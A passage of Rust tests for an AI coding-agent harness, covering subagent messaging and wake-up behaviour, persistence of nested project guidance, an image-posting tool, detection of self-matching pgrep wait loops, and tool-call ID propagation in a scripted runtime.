        !coordinator.store.contains_message(root, id).await.unwrap(),
        "the report exists only in the workspace store"
    );
    let before = serde_json::to_value(workspace.message_deliveries(id).await.unwrap()).unwrap();
    assert_eq!(before[0]["state"], "acknowledged");
    let default = coordinator
        .call_tool_as(root, "get_message_status", json!({"message_id":id}))
        .await
        .unwrap();
    assert!(default.get("message").is_none());
    let mut reconstructed = String::new();
    let mut offset = 0;
    loop {
        let status = coordinator
            .call_tool_as(
                root,
                "get_message_status",
                json!({"message_id":id,"include_message":true,"text_offset_chars":offset}),
            )
            .await
            .unwrap();
        let page = &status["message"];
        assert_eq!(page["message_id"], json!(id));
        assert!(page["event_id"].is_string() && page["sequence"].is_u64());
        assert_eq!(page["author_id"], json!(worker));
        assert_eq!(page["text_offset_chars"], offset);
        assert_eq!(page["text_redacted"], true);
        assert_eq!(
            page["attachments"],
            serde_json::to_value(&attachments).unwrap()
        );
        let chunk = page["text"].as_str().unwrap();
        assert!(chunk.chars().count() <= 4000);
        reconstructed.push_str(chunk);
        if !page["has_more"].as_bool().unwrap() {
            break;
        }
        let next = page["next_text_offset_chars"].as_u64().unwrap();
        assert!(next > offset);
        offset = next;
    }
    assert_eq!(reconstructed, expected);
    let sender = coordinator
        .call_tool_as(
            worker,
            "get_message_status",
            json!({"message_id":id,"include_message":true,"text_limit_chars":8000}),
        )
        .await
        .unwrap();
    assert_eq!(
        sender["message"]["text"].as_str().unwrap().chars().count(),
        4000
    );
    let one = coordinator
        .call_tool_as(
            root,
            "get_message_status",
            json!({"message_id":id,"include_message":true,"text_limit_chars":0}),
        )
        .await
        .unwrap();
    assert_eq!(one["message"]["text"], "é");
    assert!(coordinator.call_tool_as(root, "get_message_status", json!({"message_id":id,"include_message":true,"text_offset_chars":expected.chars().count()+1})).await.is_err());
    assert!(
        coordinator
            .call_tool_as(
                observer,
                "get_message_status",
                json!({"message_id":id,"include_message":true})
            )
            .await
            .is_err()
    );
    assert_eq!(
        serde_json::to_value(workspace.message_deliveries(id).await.unwrap()).unwrap(),
        before
    );
    assert!(
        coordinator
            .unread_messages_for_session(root)
            .await
            .unwrap()
            .is_empty()
    );
    scratch.discard().await;
}

// A durably queued HUMAN message is a turn request even for an idle/stopped
// worker, not a wake:false agent notification. Exercise actor recovery and
// duplicate admission; a dispatcher-only test cannot guard this lifecycle.
#[tokio::test]
async fn queued_human_prompt_wakes_idle_and_stopped_child_without_resuming_paused_goal() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let executor = RecordingPeerExecutor::default();
    let prompts = executor.prompts.clone();
    let mut request = launch();
    request.cwd = directory.path().to_path_buf();
    request.model = Some("gpt-6.1-sol".into());
    request.capabilities.multiplayer = false;
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        request.clone(),
        2,
        Arc::new(executor),
        store.clone(),
    )
    .unwrap();
    let mut activity = coordinator.subscribe();
    let child = coordinator
        .ensure_sidecar("worker", request.provider, request.model, None)
        .await
        .unwrap();
    let mut last_message_id = None;
    for expected_calls in 0..=2 {
        tokio::time::timeout(Duration::from_secs(10), async {
            loop {
                if coordinator.get(child.session_id).await.unwrap().status == SubagentStatus::Ready
                    && prompts.lock().unwrap().len() == expected_calls
                {
                    break;
                }
                activity.recv().await.unwrap();
            }
        })
        .await
        .unwrap();
        if expected_calls == 2 {
            break;
        }
        if expected_calls == 1 {
            let mut goal = crate::SessionGoal::new("Leave this goal paused".into(), None);
            goal.status = crate::GoalStatus::Paused;
            store
                .append(SessionEvent::new(
                    child.session_id,
                    0,
                    SessionEventKind::GoalUpdated { goal },
                ))
                .await
                .unwrap();
            coordinator.stop(&child.task_name).await.unwrap();
            tokio::time::timeout(Duration::from_secs(10), async {
                while coordinator.get(child.session_id).await.unwrap().status
                    != SubagentStatus::Stopped
                {
                    activity.recv().await.unwrap();
                }
            })
            .await
            .unwrap();
        }
        let message_id = Uuid::new_v4();
        last_message_id = Some(message_id);
        let text = format!(
            "Human turn {}: coordinate with root on this.",
            expected_calls + 1
        );
        // The frontend commits this before forwarding its child-directed command.
        store
            .admit_prompt(SessionEvent::new(
                child.session_id,
                0,
                SessionEventKind::Message {
                    message_id,
                    actor: EventActor::User,
                    text: text.clone(),
                    attachments: Vec::new(),
                    status: MessageStatus::Queued,
                    delivery: Some(PromptDelivery::Queue),
                },
            ))
            .await
            .unwrap();
        coordinator
            .prompt_child(
                &child.task_name,
                message_id,
                text,
                Vec::new(),
                PromptDelivery::Queue,
            )
            .await
            .unwrap();
    }
    assert_eq!(
        prompts.lock().unwrap().len(),
        2,
        "one turn per human admission, without another message or Escape"
    );
    assert_eq!(
        store
            .state(child.session_id)
            .await
            .unwrap()
            .goal
            .unwrap()
            .status,
        crate::GoalStatus::Paused
    );
    assert!(store.state(root).await.unwrap().goal.is_none());
    coordinator.stop(&child.task_name).await.unwrap();
    tokio::time::timeout(Duration::from_secs(10), async {
        while coordinator.get(child.session_id).await.unwrap().status != SubagentStatus::Stopped {
            activity.recv().await.unwrap();
        }
    })
    .await
    .unwrap();
    coordinator
        .prompt_child(
            &child.task_name,
            last_message_id.unwrap(),
            "retry an acknowledged human turn".into(),
            Vec::new(),
            PromptDelivery::Queue,
        )
        .await
        .unwrap();
    assert_eq!(
        coordinator.get(child.session_id).await.unwrap().status,
        SubagentStatus::Stopped,
        "retrying settled input must not revive a deliberately stopped actor"
    );
    assert_eq!(prompts.lock().unwrap().len(), 2);
    coordinator.stop_all().await;
    scratch.discard().await;
}

// Nested AGENTS.md first arrives on a tool result, which compaction can drop;
// the instructions must keep restating it so it is never lost for good.
#[tokio::test]
async fn reached_nested_guidance_stays_in_the_instructions() {
    let directory = tempdir().unwrap();
    let nested = directory.path().join("nested");
    std::fs::create_dir(&nested).unwrap();
    std::fs::write(nested.join("AGENTS.md"), "nested rule").unwrap();
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(directory.path()),
        CodingProvider::Codex,
        Uuid::new_v4(),
        false,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::FullAccess,
    );
    assert!(
        !dispatcher
            .reached_guidance_appendix()
            .contains("nested rule")
    );
    let first = dispatcher
        .call("exec", json!({"cmd": "ls nested", "blocking": true}))
        .await
        .unwrap();
    assert!(
        first["project_guidance"]
            .as_str()
            .unwrap()
            .contains("nested rule")
    );
    let second = dispatcher
        .call("exec", json!({"cmd": "ls nested", "blocking": true}))
        .await
        .unwrap();
    assert!(second.get("project_guidance").is_none());
    assert!(
        dispatcher
            .reached_guidance_appendix()
            .contains("nested rule")
    );
}

// show_image is how an agent puts a picture in front of the human: the image
// must be kept in the session store (the source may be a temp file) and land
// as a visible assistant message.
#[tokio::test]
async fn show_image_stores_a_copy_and_posts_an_assistant_message() {
    let directory = tempdir().unwrap();
    let png = b"\x89PNG\r\n\x1a\nrest-of-file";
    std::fs::write(directory.path().join("shot.png"), png).unwrap();
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(directory.path()),
        CodingProvider::Codex,
        Uuid::new_v4(),
        false,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::FullAccess,
    );
    let store = directory.path().join("store");
    dispatcher.configure_attachment_root(store.clone());
    let (events, mut received) = tokio::sync::mpsc::channel(4);
    dispatcher.set_turn_events(&events);
    dispatcher
        .call(
            "show_image",
            json!({"paths": ["shot.png"], "caption": "look"}),
        )
        .await
        .unwrap();
    std::fs::remove_file(directory.path().join("shot.png")).unwrap();
    let Some(SessionEventKind::Message {
        actor,
        text,
        attachments,
        status,
        ..
    }) = received.recv().await
    else {
        panic!("show_image posts a message");
    };
    assert_eq!(
        (actor, text.as_str(), status),
        (EventActor::Assistant, "look", MessageStatus::Complete)
    );
    assert_eq!(attachments.len(), 1);
    assert!(attachments[0].starts_with(&store));
    assert_eq!(std::fs::read(&attachments[0]).unwrap(), png);
    assert!(
        dispatcher
            .call("show_image", json!({"paths": ["missing.png"]}))
            .await
            .is_err()
    );
}

// A `pgrep -f` wait loop matches its own shell and never ends: an agent burned
// ten minutes in one before a human noticed.
#[test]
fn self_matching_pgrep_wait_loops_are_recognised() {
    use super::waits_on_self_matching_pgrep as refused;
    assert!(refused(
        r#"while pgrep -f "cargo check --workspace" >/dev/null; do sleep 10; done"#
    ));
    assert!(refused("until ! pgrep -af ninja; do sleep 5; done"));
    assert!(refused(
        "while /usr/bin/pgrep --full build; do sleep 1; done"
    ));
    assert!(!refused("pgrep -af cargo | head"));
    assert!(!refused("while pgrep cargo; do sleep 1; done"));
    assert!(!refused(
        "while read line; do echo $line; done < pgrep-notes.txt"
    ));
    // A loop body that sleeps and stops on `pgrep -f` waits forever too.
    assert!(refused(
        r#"while true; do pgrep -f "cargo build" >/dev/null || break; sleep 5; done"#
    ));
    assert!(refused(
        "while :; do if ! pgrep -af ninja >/dev/null 2>&1; then exit 0; fi; sleep 2; done"
    ));
    assert!(refused(
        r#"until [ -z "$(pgrep -f 'cargo test')" ]; do sleep 1; done"#
    ));
    // A here-document's body is data: the `while True:` of an embedded Python
    // script opens no shell loop for a later one-shot `pgrep -f` to wait in.
    assert!(!refused(
        "cat > /tmp/guard.py <<'EOF'\nimport time\nwhile True:\n    time.sleep(5)\nEOF\n\
         setsid nohup python3 /tmp/guard.py & disown\nsleep 1; pgrep -f /tmp/guard.py | head -2"
    ));
    assert!(!refused(
        "cat <<-END > notes.txt\n\twhile pgrep -f build; do sleep 1; done\n\tEND\necho ok"
    ));
    // A real wait loop after a here-document is still one.
    assert!(refused(
        "cat > a.txt <<EOF\nwhile ready\nEOF\nwhile pgrep -f cargo; do sleep 1; done"
    ));
    // `<<` with no closing line (an arithmetic shift) hides nothing.
    assert!(refused(
        "echo $(( 1 << 2 ))\nwhile pgrep -f cargo; do sleep 1; done"
    ));
    // `pgrep -f` that runs once beside a loop that terminates on its own.
    assert!(!refused(
        "cat /tmp/tests.log 2>/dev/null | tail -5; ls -t /run/jobs/ | head -3 | while read j; \
         do echo \"== $j\"; head -2 /run/jobs/$j/output.log 2>/dev/null | cut -c1-160; \
         tail -2 /run/jobs/$j/output.log | cut -c1-160; done; \
         pgrep -af 'StagedBuilds/Linux|UnrealBuildTool|cmake --build' | grep -v pgrep | cut -c1-120"
    ));
    assert!(!refused("for pid in $(pgrep -f cargo); do echo $pid; done"));
    assert!(!refused("echo 'while pgrep -f x; do sleep 1; done'"));
}

// A session that asked several peers keeps waiting until each has answered: one
// reply (seen by both the wait and the prompt) answers one followup, not all.
#[tokio::test]
async fn one_reply_answers_one_of_several_followups() {
    let (_directory, scratch, coordinator, _root, worker) = waiting_team().await;
    for text in ["first question", "second question"] {
        coordinator
            .followup_task_as(worker, "/root", text)
            .await
            .unwrap();
    }
    let (first, second) = (Uuid::new_v4(), Uuid::new_v4());
    assert!(coordinator.take_awaiting_reply(worker, first));
    assert!(coordinator.take_awaiting_reply(worker, first));
    assert!(coordinator.is_awaiting_reply(worker));
    assert!(coordinator.take_awaiting_reply(worker, second));
    assert!(!coordinator.is_awaiting_reply(worker));
    assert!(!coordinator.take_awaiting_reply(worker, Uuid::new_v4()));
    scratch.discard().await;
}

#[tokio::test]
async fn runtime_exec_propagates_outer_tool_call_id_and_sdk_helpers() {
    let root = tempfile::tempdir().unwrap();
    let img_path = root.path().join("dot.png");
    // Minimal valid 1x1 PNG.
    let mut png = Vec::new();
    let image = image::RgbaImage::from_pixel(1, 1, image::Rgba([255, 0, 0, 255]));
    image
        .write_to(&mut std::io::Cursor::new(&mut png), image::ImageFormat::Png)
        .unwrap();
    std::fs::write(&img_path, &png).unwrap();

    let dispatcher = AgentToolDispatcher::new(
        crate::session::SessionGoalTools::disconnected(),
        crate::session::SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(root.path()),
        crate::CodingProvider::Codex,
        Uuid::new_v4(),
        false,
        None,
        None,
        root.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        crate::PermissionMode::FullAccess,
    );
    let (event_tx, mut event_rx) = tokio::sync::mpsc::channel(64);
    dispatcher.set_turn_events(&event_tx);

    let outer_id = "call_runtime_outer_123";
    let result = dispatcher
        .call_action(
            outer_id,
            "runtime_exec",
            json!({
                "code": r#"
w1 = borg.write("demo.txt", "line1\nline2\n")
w2 = borg.write("demo.txt", "line1\nupdated\n")
e1 = borg.edit("demo.txt", "updated", "final")
batch_out = borg.batch([("read", {"path": "demo.txt"}), ("sh", "echo ok")])
img = borg.image("dot.png")
{"w2_changes": w2.get("changes"), "text": batch_out[0]["text"], "sh": batch_out[1]["stdout"].strip(), "img": img}
"#
            }),
            true,
            None,
        )
        .await
        .unwrap();

    // Staged image attachment lifted onto the runtime_exec result without leaking base64 in value/stdout.
    let attachments = result[crate::native_harness::TOOL_RESULT_ATTACHMENTS_KEY]
        .as_array()
        .expect("borg.image must stage model attachments");
    assert_eq!(attachments.len(), 1);
    assert_eq!(attachments[0]["media_type"], "image/png");
    assert!(
        !result["stdout"]
            .as_str()
            .unwrap_or_default()
            .contains("data_base64")
    );

    // Overwrite produced a unified diff in changes that tool_presentation turns into a diff view.
    let val = &result["value"];
    assert_eq!(val["text"], "line1\nfinal\n");
    assert_eq!(val["sh"], "ok");
    let changes = val["w2_changes"]
        .as_array()
        .expect("overwrite must include changes");
    assert_eq!(changes[0]["path"], "demo.txt");
    let diff = changes[0]["diff"].as_str().unwrap();
    assert!(
        diff.contains("-line2") && diff.contains("+updated"),
        "{diff}"
    );
    let presented = crate::project_tool_presentation(
        "write_file",
        &json!({"path": "demo.txt", "content": "line1\nupdated\n", "overwrite": true}),
        Some(&json!({"changes": changes}).to_string()),
        false,
    );
    assert_eq!(
        presented.output.as_ref().map(|b| b.language.as_str()),
        Some("diff:txt")
    );

    // Every nested ToolStarted/ToolCompleted emitted during the script carries the real outer_id.
    drop(event_tx);
    let mut started = Vec::new();
    let mut completed = Vec::new();
    while let Some(event) = event_rx.recv().await {
        match event {
            crate::SessionEventKind::ToolStarted {
                name,
                parent_tool_call_id,
                ..
            } => {
                assert_eq!(parent_tool_call_id.as_deref(), Some(outer_id));
                started.push(name);
            }
            crate::SessionEventKind::ToolCompleted {
                parent_tool_call_id,
                ..
            } => {
                assert_eq!(parent_tool_call_id.as_deref(), Some(outer_id));
                completed.push(());
            }
            _ => {}
        }
    }
    assert!(started.contains(&"write_file".to_string()), "{started:?}");
    assert!(started.contains(&"edit_file".to_string()), "{started:?}");
    assert!(started.contains(&"read_file".to_string()), "{started:?}");
    assert!(started.contains(&"exec".to_string()), "{started:?}");
    assert_eq!(started.len(), completed.len());
}
